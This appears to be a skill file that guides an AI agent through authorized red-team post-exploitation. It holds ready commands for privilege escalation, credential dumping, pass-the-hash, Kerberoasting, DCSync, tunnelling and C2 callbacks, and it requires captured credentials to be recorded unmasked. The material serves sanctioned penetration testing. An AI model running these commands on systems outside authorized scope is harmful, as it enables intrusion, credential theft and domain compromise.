---
name: redteam-ops
description: Call this skill when doing post-exploitation after obtaining initial access or a usable credential — privilege escalation, credential collection, lateral movement, domain-specific operations, tunnels and data acquisition, plus the evidence and boundary discipline for every step. Use when the worker intent involves post-exploitation / privilege escalation / lateral movement / domain / internal network.
compatibility: "Mixed - the Linux post-exploitation runs in the sandbox; accesschk.exe and the other Windows-only utilities need a Windows host."
tags:
  cwe: [CWE-269, CWE-522, CWE-250, CWE-732]
  attack: [TA0004, TA0008, TA0006, TA0005, TA0010]
  class: [post-exploitation, privilege-escalation, lateral-movement, credential-access]
---

# Red Team Post-Exploitation Methodology

## Boundaries and prohibitions

- Operate only within the authorized scope and follow the 【operation constraints】; verify with the minimum single step, no bulk operations, no destruction.
- Do not delete/tamper with business data; for sensitive data stop at the point (proving that it is accessible is enough), do not export it in bulk, do not keep it, do not pass it on.
- Persistence is only demonstrated as feasible (write a fact describing the technique and the conditions), and **do not actually deploy** a long-term backdoor.
- Every operation must leave evidence (screenshot/command output/traffic ID), and credentials and tokens must be written into the fact **in full** (no abbreviation, no masking — this is the ammunition for the subsequent lateral movement).

## Stage 0: Stabilize the foothold

1. Confirm the identity and the privileges: `whoami / id`, `whoami /priv` (Windows), `hostname`.
2. Confirm the network position: `ip addr` / `ifconfig` / `route print`, and mark the reachable internal ranges (which ranges are worth moving laterally into).
3. Map the defense surface: whether there is an EDR/AV (`ps aux | grep -i defend`, Windows Defender events), and whether egress is restricted.
4. **First write a fact** recording the "initial access point + identity + reachable ranges" — the later intents continue from it.

## Stage 1: Privilege escalation

### Linux quick reference
- `sudo -l` (check against GTFOBins); whether `id` is in the docker/lxd/disk group;
- SUID: `find / -perm -4000 -type f 2>/dev/null` (check against GTFOBins);
- Scheduled tasks: `cat /etc/crontab`, `ls -la /etc/cron.d/`, `crontab -l` (a writable script = privilege escalation);
- Writable service configuration: `systemctl list-units --type=service` + `ls -la /etc/systemd/system/`;
- Kernel/distribution version → `search_vulns` for local privilege escalation CVEs (run `uname -a`, `cat /etc/os-release` first);
- Environment and history: `env`, `~/.bash_history`, `~/.ssh/`, the writability of `/etc/passwd`;
- Plan to use linpeas/pspy (the host tools are already installed): save the `linpeas.sh` output as an evidence file.

### Windows quick reference
- `whoami /priv`: SeImpersonate/SeAssignPrimaryToken → the Potato family; SeDebug → inject into LSASS;
- `whoami /groups`: whether it is a local administrator / a domain group;
- Unquoted service paths: `wmic service get name,pathname,startmode | findstr /i "auto"`;
- Scheduled task and service permissions: `schtasks /query /fo LIST /v`, `accesschk.exe`;
- Stored credentials: `cmdkey /list`, browser profiles, `Get-ChildItem -Recurse -Force $env:APPDATA`;
- Use winPEAS for a full checkup (host tool).

## Stage 2: Credential collection

- Linux: `/etc/shadow` (when readable), application configuration (.env / config.php / application.yml / settings.py),
  SSH private keys, database connection strings, cloud metadata (see the cloud skills), CI/CD tokens;
- Windows: LSASS dump (requires privileges), SAM/SYSTEM, DPAPI, group policy preferences GPP;
- Every time you obtain a set of credentials: **immediately record it in a fact** (username/password or hash/source host/applicable service), and use `auth_request`
  to assemble the verification request (HTTP side) or `netexec`/`smbclient` to verify (SMB side);
- **Do not brute force accounts**: at most 2-3 attempts before determining the lockout policy; check `net accounts` before spraying domain accounts.

## Stage 3: Lateral movement

1. Connect directly with the existing credentials: SSH/RDP/SMB/WinRM/database (first run `nmap -sV -p 22,445,3389,5985,1433` to confirm the open surface);
2. impacket: `psexec.py` / `wmiexec.py` / `smbexec.py` / `secretsdump.py` (the command wrappers are already included);
3. Pass-the-hash / Pass-the-ticket: `impacket-wmiexec -hashes :<NTLM> user@host`;
4. Tunnels: `chisel` (HTTP tunnel), `ligolo-ng` (TUN), `ssh -D` (socks5); prefer the form the target's egress allows;
5. Converge the lateral scan: only hit the ranges whose ownership is already proven, `nmap -sT --top-ports 100 -iL ips.txt`;
6. Record the provenance of every hop: from which host, with which credentials, to which host — if one link of the fact chain is missing, the report is not credible.

## Stage 4: Windows domain environment operations

- Enumeration: `net user /domain`, `net group "Domain Admins" /domain`, `Get-ADUser -Filter *`;
- Kerberoasting: `impacket-GetUserSPNs domain/user:pass -dc-ip <DC> -request` → hashcat -m 13100;
- AS-REP: `impacket-GetNPUsers domain/ -usersfile users.txt -no-pass -format hashcat`;
- DCSync: `impacket-secretsdump domain/admin:pass@dc` (requires the Replicating Directory Changes privilege);
- ADCS: `certipy find -u user@domain -p pass -dc-ip dc` (ESC1-ESC8 template misconfiguration);
- Delegation: `impacket-findDelegation`;
- BloodHound is optional for visualizing the attack path (SharpHound collection → analysis); write the key paths into a fact.

## Stage 5: Data acquisition and goal achievement

- First clarify "what to prove": backend privilege / readability of a certain class of data / controllability of a certain interface — prove it with the minimum read, do not dump the database;
- Read-only database proof: `SELECT ... LIMIT 1`; take only one sample of a file;
- Every data read requires `save_evidence` and you are accountable for the source_url/file name;
- **Register the new services / new assets obtained by lateral movement into the asset inventory** (`insert_assets` / `add_task_scope`),
  and plan the next step for the untested assets with `list_untested_assets`.

## Callback and C2 (built into the platform, do not build your own)

- `listener_start` starts the listener and returns the resolved callback address; generate the payload directly with the returned address;
- The callbacks land in `listener_sessions`, keep the evidence per session; **do not** build your own public C2;
- The egress form follows the platform C2 configuration (direct / SSH relay / manual), do not open public ports on your own initiative.

## Evidence and failure handling

- Failures must also be recorded in a fact ("tested X, no Y"), to avoid repeated attempts and repeated narration in the report;
- When a privilege escalation / lateral movement attempt is blocked (EDR/WAF/policy) → record the blocking form and the preconditions, do not keep hammering;
- confidence: directly seen = observed, inferred = inferred; an inference cannot be promoted to finding evidence.
